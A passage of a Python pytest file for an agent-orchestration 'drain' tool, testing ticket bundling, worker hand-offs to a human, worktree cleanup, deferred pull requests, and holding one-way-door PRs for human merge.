
    mem = tracker.MemoryTracker(
        [
            mem_issue(1, ["spec", "in-progress"]),
            mem_issue(2, ["in-progress"], parent=1),
            mem_issue(3, ["in-progress"], body="Part of other/repo#12\n"),
        ]
    )
    ctx.tracker = mem
    assert d.claimed_slices(ctx, 1) == [2], (
        "ticket 3's parent is malformed: not this spec's"
    )
    d._PARENTS.clear()
    ctx.tracker = tracker.MemoryTracker(
        [
            mem_issue(1, ["spec", "in-progress"]),
            mem_issue(2, ["in-progress"], parent=1),
        ],
        broken={"parent_link:2": "boom"},
    )
    with pytest.raises(d.DrainError, match="boom"):
        d.claimed_slices(ctx, 1)


def test_anchor_on_a_downstream_spec_is_refused_before_a_resumable_bundle_is_taken_2301(
    sb,
):
    _cross_spec_state(sb, SPEC)
    st = sb.state()
    st["issues"]["30"] = {
        "title": "t",
        "state": "open",
        "body": "x",
        "labels": ["in-progress"],
    }
    st["comments"] = [["30", "drain anchor: implement-30"]]
    sb.save(st)
    r = sb.drain("--anchor", "10", "--once", env={"HERDR_GONE": "1"})
    assert "--anchor #10 waits on spec #20" in r.stdout + r.stderr
    assert sb.dispatch_runs() == [] and sb.handed_comment(30) == []


def test_a_failed_wait_for_a_slot_withdraws_the_anchor_note_2301(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"AT_CAP_TIMES": "9", "AWAIT_FAIL": "1"})
    posted = [b for _, b in sb.raw_state()["comments"]]
    assert any(b.startswith("drain anchor withdrawn:") for b in posted), posted
    assert rendered(posted) == "BODY\n"
    hand_dispatch(sb, 1)
    sb.drain("--once", env={"HERDR_GONE": "1"})
    assert sb.labels(1) == ["in-progress"] and sb.handed_comment(1) == []


# --- #2303: smaller absent-answer and dead-promise fixes ---------------------------------------

SHA40 = "a" * 40


@pytest.mark.parametrize(
    "body, expected",
    [
        (f"Seam run at: {SHA40}", SHA40),
        (f"Seam run at: {SHA40}\nSeam run at: {SHA40}", SHA40),
        (f"Seam run at: {SHA40}\nSeam run at: abc1234", None),
        (f"Seam run at: abc1234\nSeam run at: {SHA40}", None),
        (f"Seam run at: {SHA40} (green)", None),
        (f"Seam run at: {SHA40}\nSeam run at: {'b' * 40}", None),
        ("no line", None),
    ],
)
def test_a_seam_run_line_that_is_not_a_bare_full_sha_keeps_the_rerun_2303(
    d, body, expected
):
    assert d.worker_ran_on(body) == expected


def test_stop_worker_says_whether_the_pane_is_closed_2303(d, monkeypatch):
    import shellcmd

    closed = []
    monkeypatch.setattr(shellcmd, "herdr", lambda args, **kw: closed.append(args))
    monkeypatch.setattr(d, "agent_info", lambda name: {"pane_id": "p1"})
    assert d.stop_worker("w") is True and closed == [["pane", "close", "p1"]]
    monkeypatch.setattr(d, "agent_info", lambda name: None)
    assert d.stop_worker("w") is True, "a worker already gone has no pane left"

    def cannot_ask(name):
        raise d.DrainStop("herdr is down")

    monkeypatch.setattr(d, "agent_info", cannot_ask)
    assert d.stop_worker("w") is False, "a herdr that cannot be asked closed nothing"
    monkeypatch.setattr(d, "agent_info", lambda name: {"pane_id": "p1"})

    def refuse(args, **kw):
        raise shellcmd.CmdError("herdr pane close p1: refused")

    monkeypatch.setattr(shellcmd, "herdr", refuse)
    assert d.stop_worker("w") is False


@pytest.mark.parametrize(
    "closed, said", [(True, "pane is closed"), (False, "may still be running")]
)
def test_a_handoff_comment_says_the_pane_is_closed_only_when_it_is_2303(
    d, ctx, monkeypatch, closed, said
):
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [mem_issue(5, ["in-progress"], assignees=[{"login": "me"}])]
    )
    monkeypatch.setattr(d, "stop_worker", lambda name: closed)
    monkeypatch.setattr(d, "bundle_of", lambda ctx, anchor, kind: [5])
    d.hand_to_chris(ctx, 5, "boom.", d.TICKET)
    comment = ctx.tracker.issue(5)["comments"][-1]["body"]
    assert said in comment
    assert ("pane is closed" in comment) is closed


def test_an_unreadable_jobs_directory_is_not_no_job_2303(d, tmp_path, monkeypatch):
    blocked = tmp_path / "jobs-is-a-file"
    blocked.write_text("")
    monkeypatch.setattr(d, "JOBS_DIR", str(blocked))
    with pytest.raises(d.DrainError, match="jobs"):
        d.live_job(str(tmp_path))
    monkeypatch.setattr(d, "JOBS_DIR", str(tmp_path / "missing"))
    assert d.live_job(str(tmp_path)) is None


def test_a_failed_fetch_is_a_deploy_failure_even_when_the_stale_main_declares_none_2303(
    d, ctx, monkeypatch
):
    ctx.default = "origin/main"

    def git(args, cwd=None, **kw):
        if args[0] == "fetch":
            raise d.DrainError("no route to origin")
        return ""

    monkeypatch.setattr(d, "git", git)
    monkeypatch.setattr(
        d.selector_check, "deploy_of", lambda root, default: (None, None)
    )
    result = d.deploy_after_merge(ctx, "abc")
    assert result is not None, "a failed fetch must not read as no deploy"
    assert "git fetch failed" in result["why"]


def test_a_chooser_line_with_prose_beside_its_numbers_bundles_the_anchor_alone_and_says_why_2303(
    sb,
):
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain("--once", env={"CHOOSER_SAY": "drain bundle: 1 (not #2 or #3)"})
    assert sb.dispatch_runs()[0]["tickets"] == ["1"]
    notes = [
        b
        for i, b in sb.state()["comments"]
        if i == "1" and b.startswith("drain chooser:")
    ]
    assert len(notes) == 1 and "not bare ticket numbers" in notes[0], notes


@pytest.mark.parametrize(
    "say", ["drain bundle: none", "drain bundle: 2 3", "drain bundle: 9"]
)
def test_a_chooser_line_with_no_anchor_first_bundles_the_anchor_alone_and_says_why_2303(
    sb, say
):
    sb.write_state({1: {}, 2: {}, 3: {}})
    sb.drain("--once", env={"CHOOSER_SAY": say})
    assert sb.dispatch_runs()[0]["tickets"] == ["1"]
    assert [
        b
        for i, b in sb.state()["comments"]
        if i == "1" and b.startswith("drain chooser:")
    ], say


def test_a_landing_not_verified_after_a_failed_fetch_is_never_recorded_as_moot_2303(
    d, ctx, monkeypatch
):
    ctx.default = "origin/main"
    monkeypatch.setattr(d, "cleanup_notes", lambda ctx, branch: [])

    def git(args, cwd=None, **kw):
        raise d.DrainError("no route to origin")

    monkeypatch.setattr(d, "git", git)
    monkeypatch.setattr(d, "closing_commit", lambda ctx, n: None)
    monkeypatch.setattr(d, "closes_commit", lambda ctx, n: None)
    [result] = d.finish_closed(ctx, "implement-1", [1])
    assert result["outcome"] == d.UNVERIFIED
    assert "landing not verified" in result["via"] and "fetch" in result["via"]
    monkeypatch.setattr(d, "git", lambda args, cwd=None, **kw: "")
    [result] = d.finish_closed(ctx, "implement-1", [1])
    assert result["outcome"] == d.CLOSED, "with a good fetch an absent commit is moot"


def test_a_resume_prompt_that_fails_is_handed_over_not_nudged_2303(d, ctx, monkeypatch):
    ResumeRig(d, ctx, monkeypatch)
    monkeypatch.setattr(
        d, "run_group", lambda cmd, cwd, timeout, preexec=None: (1, "timed out")
    )
    with pytest.raises(d.IdleAfterResume, match="resume prompt failed"):
        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])


def test_a_blocked_worker_with_no_pr_past_the_grace_is_handed_over_without_a_nudge_2303(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch)
    monkeypatch.setattr(d, "agent_status", lambda name: "blocked")
    with pytest.raises(d.IdleAfterResume, match="blocked"):
        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])
    assert rig.prompts == []


def test_a_queue_emptied_only_by_dispatch_read_failures_does_not_end_as_a_bare_nothing_to_drain_2303(
    sb,
):
    sb.write_state({1: {}})
    r = sb.drain(env={"READ_FAIL_TICKETS": "1"})
    assert "no startable ticket" not in r.stdout, r.stdout
    assert "nothing to drain" not in r.stdout, r.stdout
    assert r.returncode == 1, r.stdout
    assert "stopped: every ready ticket's dispatch could not read GitHub" in r.stdout
    assert "#1 dispatch could not read GitHub for it" in r.stdout


def test_a_deferred_pr_merged_by_hand_is_dropped_from_the_summary_2303(d, ctx):
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [], pr_views={7: {"state": "MERGED"}, 8: {"state": "OPEN"}}
    )
    prog = d.Progress(None)
    prog.deferred = {
        1: {"tickets": [1], "via": "u7", "pr": 7, "line": "x", "outcome": d.DEFERRED},
        2: {"tickets": [2], "via": "u8", "pr": 8, "line": "x", "outcome": d.DEFERRED},
        3: {"tickets": [3], "via": "u9", "pr": 9, "line": "x", "outcome": d.DEFERRED},
    }
    d.drop_settled_deferred(ctx, prog)
    assert sorted(prog.deferred) == [2, 3], (
        "merged is dropped; open and unreadable stay"
    )


def test_a_resumed_first_bundle_keeps_the_queue_it_read_as_the_passed_over_list_2303(
    d, ctx, monkeypatch
):
    queue, waiting, passed = [(4, "t4", d.TICKET)], [], [(4, "workspace kept")]
    monkeypatch.setattr(
        d, "read_frontier", lambda ctx, retry: (queue, waiting, [], passed, None)
    )
    monkeypatch.setattr(d, "say", lambda text: None)
    monkeypatch.setattr(d, "title_of", lambda ctx, n: "t")
    prog = d.Progress(None)
    d.preflight_for_resume(ctx, prog)
    assert prog.seen == (queue, waiting, passed)


def test_a_chooser_line_whose_other_numbers_are_no_candidates_leaves_a_comment_2303(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env={"CHOOSER_SAY": "drain bundle: 1 9"})
    assert sb.dispatch_runs()[0]["tickets"] == ["1"]
    assert [
        b
        for i, b in sb.state()["comments"]
        if i == "1" and b.startswith("drain chooser:")
    ]


def test_a_deferred_result_names_its_pr_2303(d, ctx):
    exc = d.Deferred("line", view={"number": 7, "url": "u7"})
    assert d.defer(ctx, [1], exc)["pr"] == 7


def test_the_drain_drops_a_deferred_pr_merged_by_hand_before_its_summary_2303(
    d, ctx, monkeypatch
):
    import tracker

    ctx.tracker = tracker.MemoryTracker([], pr_views={7: {"state": "MERGED"}})
    ctx.want = None

    def pick(ctx, prog):
        prog.deferred[1] = {
            "tickets": [1],
            "via": "u7",
            "pr": 7,
            "line": "x",
            "outcome": d.DEFERRED,
        }
        prog.cause, prog.seen = "queue empty", ([], [], [])

    monkeypatch.setattr(d, "next_anchor", pick)
    assert d.drain(ctx, 1, "--once").deferred == []


def test_a_slice_pane_herdr_could_not_close_is_not_worded_as_closed_2303(
    d, ctx, monkeypatch
):
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [mem_issue(5, ["in-progress"]), mem_issue(6, ["in-progress"], parent=5)]
    )
    monkeypatch.setattr(d, "stop_worker", lambda name: not name.endswith("-6"))
    monkeypatch.setattr(d, "bundle_of", lambda ctx, anchor, kind: [5, 6])
    d.hand_to_chris(ctx, 5, "boom.", d.SPEC)
    assert "may still be running" in ctx.tracker.issue(5)["comments"][-1]["body"]


BLOCKED_BY_4 = "## Blocked by\n\n- #4\n"


def add_worktree(sb, n=1):
    """A kept workspace and branch `implement-<n>`, as a hand-over leaves them."""
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        f"implement-{n}",
        sb.worktree(n),
        "origin/main",
    )


HANDED = [
    ["1", "drain anchor: implement-1"],
    ["1", "drain could not land this ticket (x)"],
]


def spec_waiting_state(sb, slice3=None):
    """Spec #1 whose slice #2 its run builds and closes, and whose slice #3 stays blocked by #4."""
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1},
            3: slice3 or {"parent": 1, "body": BLOCKED_BY_4},
            4: {"labels": []},
        }
    )


WAIT_ENV = {
    "SPEC_SLICES": "2",
    "FAIL_TICKETS": "1",
    "CLOSE_AT": "0",
    "CLOSE_ISSUES": "2",
}


def test_a_spec_run_idle_with_no_pr_whose_open_slices_are_all_blocked_is_waiting_not_handed_over_2317(
    sb,
):
    spec_waiting_state(sb)
    r = sb.drain("--once", env=WAIT_ENV)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "handed to Chris" not in r.stdout
    assert "stopped:" not in r.stdout
    assert "nothing to drain" not in r.stdout
    assert "bundle ended: #1  waiting on #4" in r.stdout
    assert "spec runs waiting on blockers:\n  #1  waiting on #4" in r.stdout
    assert "in-progress" in sb.labels(1) and "ready-for-human" not in sb.labels(1)
    assert sb.handed_comment(1) == []
    assert Path(sb.repo, ".claude", "worktrees", "spec-1").is_dir()
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]], (
        "a spec run waiting on a blocker is not prompted to finish"
    )


def test_a_spec_run_with_a_ready_slice_left_is_still_a_failed_build_2317(sb):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1},
            3: {"parent": 1},
            4: {"parent": 1, "body": "## Blocked by\n\n- #5\n"},
            5: {"labels": []},
        }
    )
    r = sb.drain("--once", env={"SPEC_SLICES": "2", "FAIL_TICKETS": "1"})
    assert "waiting on" not in r.stdout
    assert "handed to Chris" in r.stdout


def test_a_spec_run_with_an_unresolved_slice_is_not_waiting_2317(sb):
    ambiguous = BLOCKED_BY_4 + "\n" + BLOCKED_BY_4
    spec_waiting_state(sb, {"parent": 1, "body": ambiguous})
    r = sb.drain("--once", env=WAIT_ENV)
    assert "waiting on" not in r.stdout
    assert "handed to Chris" in r.stdout


@pytest.mark.parametrize(
    "buckets, human, expect",
    [
        ({"slice": [{"spec": 1}], "blocked": [], "unresolved": []}, [], []),
        (
            {
                "slice": [],
                "blocked": [{"number": 3, "blockers": [4]}],
                "unresolved": [],
            },
            [3],
            [],
        ),
        (
            {"slice": [], "blocked": [{"number": 3, "blockers": []}], "unresolved": []},
            [],
            [],
        ),
        (
            {
                "slice": [],
                "blocked": [
                    {"number": 3, "blockers": [4]},
                    {"number": 5, "blockers": []},
                ],
                "unresolved": [],
            },
            [],
            [],
        ),
        ({"slice": [], "blocked": [], "unresolved": [{"number": 3}]}, [], []),
        (
            {
                "slice": [],
                "blocked": [
                    {"number": 3, "blockers": [4]},
                    {"number": 5, "blockers": [6, 4]},
                ],
                "unresolved": [],
            },
            [],
            [4, 6],
        ),
    ],
)
def test_a_spec_is_waiting_only_when_every_open_slice_names_a_blocker_2317(
    d, monkeypatch, buckets, human, expect
):
    import types

    issues = [mem_issue(n, ["ready-for-agent"]) for n in (3, 5)]
    ctx = types.SimpleNamespace(
        repo="o/r", tracker=types.SimpleNamespace(issues=lambda label: issues)
    )
    monkeypatch.setattr(d.frontier, "frontier", lambda *a, **k: buckets)
    monkeypatch.setattr(d, "parent_number", lambda ctx, issue: 1)
    monkeypatch.setattr(d, "native_blockers", lambda ctx, issue: ())
    monkeypatch.setattr(
        d, "human_held_specs", lambda ctx, specs: {1: "x"} if human else {}
    )
    assert d.spec_waiting_on(ctx, 1) == expect


def test_waiting_specs_count_as_bundles_and_no_failure_2317():
    mod = _drain_mod()
    mod.say = lambda text: None
    ctx = type("Ctx", (), {"log_dir": "/logs"})()
    prog = mod.Progress(None)
    prog.failures = 1
    prog.deferred[9] = {"outcome": mod.DEFERRED}
    for spec in (1, 5, 9):
        waiting = {"outcome": mod.WAITING, "tickets": [spec], "blockers": [4]}
        assert mod.record_bundle(ctx, prog, spec, mod.SPEC, [waiting], None) is None
    assert (prog.failures, prog.done, prog.handed) == (0, 3, [])
    assert len(prog.waiting) == 3
    assert 9 not in prog.deferred, (
        "a waiting outcome releases deferred PRs like any other"
    )


def test_a_ticket_handed_over_and_readied_again_gets_a_fresh_build_2317(sb):
    sb.write_state({1: {}}, comments=HANDED)
    add_worktree(sb)
    r = sb.drain("--once")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "moved aside: #1 workspace and branch implement-1 -> attempt-1-1" in r.stdout
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"]
    assert "attempt-1-1" in sb.git(sb.repo, "branch", "--list")
    assert Path(sb.repo, ".claude", "worktrees", "attempt-1-1").is_dir()


def test_a_branch_left_behind_with_no_workspace_is_moved_aside_too_2317(sb):
    sb.write_state({1: {}}, comments=HANDED)
    sb.git(sb.repo, "branch", "implement-1", "origin/main")
    r = sb.drain("--once")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "moved aside: #1 branch implement-1 -> attempt-1-1" in r.stdout
    assert [c["n"] for c in sb.dispatch_runs()] == ["1"]
    assert "attempt-1-1" in sb.git(sb.repo, "branch", "--list")


def test_a_kept_workspace_with_no_hand_over_note_is_left_alone_2317(sb):
    sb.write_state({1: {}})
    add_worktree(sb)
    r = sb.drain("--once")
    assert "moved aside" not in r.stdout
    assert sb.dispatch_runs() == []
    assert "implement-1" in sb.git(sb.repo, "branch", "--list")


def test_a_second_hand_over_moves_aside_to_the_next_free_attempt_name_2317(sb):
    sb.write_state({1: {}}, comments=HANDED)
    sb.git(sb.repo, "branch", "attempt-1-1", "origin/main")
    add_worktree(sb)
    r = sb.drain("--once")
    assert "implement-1 -> attempt-1-2" in r.stdout


def test_a_handed_over_ticket_with_an_open_pr_is_kept_and_said_2317(sb):
    sb.write_state(
        {1: {}},
        comments=HANDED,
        prs={
            "implement-1": {
                "number": 101,
                "url": "https://example.test/pull/101",
                "head": "x",
                "closes": [1],
                "draft": False,
                "status": "CLEAN",
            }
        },
    )
    add_worktree(sb)
    r = sb.drain("--once")
    assert "moved aside" not in r.stdout
    assert "kept: #1 implement-1 has an open PR" in r.stdout
    assert sb.dispatch_runs() == []
    assert "implement-1" in sb.git(sb.repo, "branch", "--list")


@pytest.mark.parametrize("label", ["in-progress", "ready-for-human"])
def test_a_claimed_or_human_held_ticket_is_never_moved_aside_2317(sb, label):
    sb.write_state({1: {"labels": ["ready-for-agent", label]}}, comments=HANDED)
    add_worktree(sb)
    r = sb.drain("--once")
    assert "moved aside" not in r.stdout
    assert "implement-1" in sb.git(sb.repo, "branch", "--list")


def test_a_move_that_fails_puts_the_branch_back_and_says_so_2317(sb):
    sb.write_state({1: {}}, comments=HANDED)
    add_worktree(sb)
    sb.git(sb.repo, "worktree", "lock", sb.worktree(1))
    r = sb.drain("--once")
    assert "not moved aside: #1 implement-1" in r.stdout
    assert "\nmoved aside:" not in r.stdout
    branches = sb.git(sb.repo, "branch", "--list")
    assert "implement-1" in branches and "attempt-1-1" not in branches
    assert sb.dispatch_runs() == []


AGENT_ID = "a503d30c019106b32"


@pytest.fixture
def subagent_run(d, ctx, tmp_path, monkeypatch):
    """A spec run whose slice #2 is a subagent: a real run file naming this checkout, and
    the agent's isolation worktree. herdr knows no pane for any slice."""
    import runfile

    root = tmp_path / "repo"
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    ctx.root = os.path.realpath(root)
    cache = tmp_path / "spec-run"
    monkeypatch.setenv("SPEC_RUN_CACHE_DIR", str(cache))
    tree = Path(ctx.root, ".claude", "worktrees", f"agent-{AGENT_ID}")
    tree.mkdir(parents=True)
    runfile.start("run-1", root=str(cache), repo=ctx.root)
    runfile.clump("run-1", [2], str(tree), AGENT_ID, root=str(cache))
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2])
    monkeypatch.setattr(d, "agent_status", lambda name: None)
    return types.SimpleNamespace(cache=cache, tree=str(tree), root=ctx.root)


def test_a_subagent_slice_with_a_live_job_in_its_worktree_is_working(
    d, ctx, subagent_run, monkeypatch
):
    live = {subagent_run.tree: "tests-2"}
    monkeypatch.setattr(d, "live_job", lambda ws: live.get(ws))
    assert d.slices_working(ctx, 1) is True
    live.clear()
    assert d.slices_working(ctx, 1) is False


def test_a_subagent_slices_shell_is_found_though_its_session_sits_elsewhere(
    d, ctx, subagent_run, tmp_path
):
    # The subagent's session is the controller's own process: only the shell is in the
    # worktree.
    body = f"(cd {subagent_run.tree} && exec {SHELL.removesuffix(' &')}) &"
    with session(tmp_path, tmp_path / "controller", body):
        assert d.live_shell(subagent_run.tree) is False
        assert d.slices_working(ctx, 1) is True
    assert d.slices_working(ctx, 1) is False


@pytest.mark.parametrize("case", ["landed", "another-repo"])
def test_a_subagent_clump_that_is_not_this_runs_live_work_is_not_working(
    d, ctx, subagent_run, tmp_path, monkeypatch, case
):
    monkeypatch.setattr(d, "live_job", lambda ws: "tests-2")
    if case == "landed":
        record = json.loads((subagent_run.cache / "run-1.json").read_text())
        record["clumps"][0]["landed"] = "a" * 40
        (subagent_run.cache / "run-1.json").write_text(json.dumps(record))
    else:
        ctx.root = str(tmp_path / "other")
    assert d.slices_working(ctx, 1) is False, case


@pytest.mark.parametrize("text", ["{", '{"repo": "ROOT"}'])
def test_a_run_file_that_cannot_be_read_is_a_failed_look_not_an_idle_slice(
    d, ctx, subagent_run, monkeypatch, text
):
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [3])
    (subagent_run.cache / "run-2.json").write_text(
        text.replace("ROOT", subagent_run.root)
    )
    (subagent_run.cache / "run-2.json.lock").write_text("")
    with pytest.raises(d.DrainError, match="run-2"):
        d.slices_working(ctx, 1)


def test_a_landed_subagent_slice_beside_an_unread_run_file_is_not_working(
    d, ctx, subagent_run
):
    """A landed slice stays claimed until the integration PR and has no pane: another
    run file failing to parse is no reason to fail the look at it."""
    import fixture_identity
    import runfile

    subprocess.run(
        ["git", "-C", subagent_run.root, "commit", "-q", "--allow-empty", "-m", "x"],
        check=True,
        env={**os.environ, **fixture_identity.env()},
    )
    sha = subprocess.run(
        ["git", "-C", subagent_run.root, "rev-parse", "HEAD"],
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()
    runfile.land("run-1", 2, sha, root=str(subagent_run.cache))
    (subagent_run.cache / "run-2.json").write_text("{")
    (subagent_run.cache / "run-2.json.lock").write_text("")
    assert d.slices_working(ctx, 1) is False


def test_a_candidates_file_beside_the_run_files_is_not_read_as_a_run(
    d, ctx, subagent_run, monkeypatch
):
    # Slice #3 has no pane and no worktree, so an unread run file would raise for it.
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: [2, 3])
    (subagent_run.cache / "run-1.candidates.json").write_text("[")
    assert d.slices_working(ctx, 1) is False


@pytest.mark.parametrize("door", ["", "Door: one-way: a version published"])
def test_a_pr_without_a_two_way_door_goes_to_chris_and_is_not_merged_2424(sb, door):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"DOOR": door})
    assert "handed to Chris: https://example.test/pull/101 one-way door:" in r.stdout
    assert "merged  " not in r.stdout
    assert "ready-for-human" in sb.labels(1)
    [comment] = sb.handed_comment(1)
    assert "! gh pr merge 101 --repo " in comment and "--match-head-commit " in comment
    assert "selector_check.py deploy --root . --before " in comment
    assert "merge-cleanup --repo " in comment and "implement-1`" in comment
    assert not [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]


def test_one_way_prs_in_a_row_do_not_stop_the_loop_2424(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    r = sb.drain(env={"DOOR": ""})
    assert "bundles in a row" not in r.stdout
    assert r.stdout.count("handed to Chris: https://") == 3, r.stdout


def test_a_door_hold_ends_the_run_of_failures_and_its_words_alone_do_not_2424():
    mod = _drain_mod()
    mod.say = lambda text: None
    mod.hand_to_chris = lambda ctx, anchor, reason, kind: [anchor]
    ctx = type("Ctx", (), {"log_dir": "/logs"})()
    prog = mod.Progress(None)
    prog.failures = 1
    door = mod.DoorReason("one-way door: money spent")
    assert mod.record_bundle(ctx, prog, 1, mod.TICKET, None, door) is None
    assert prog.failures == 0
    said = "visual check: the page reads one-way door:"
    assert mod.record_bundle(ctx, prog, 2, mod.TICKET, None, said) is None
    assert prog.failures == 1
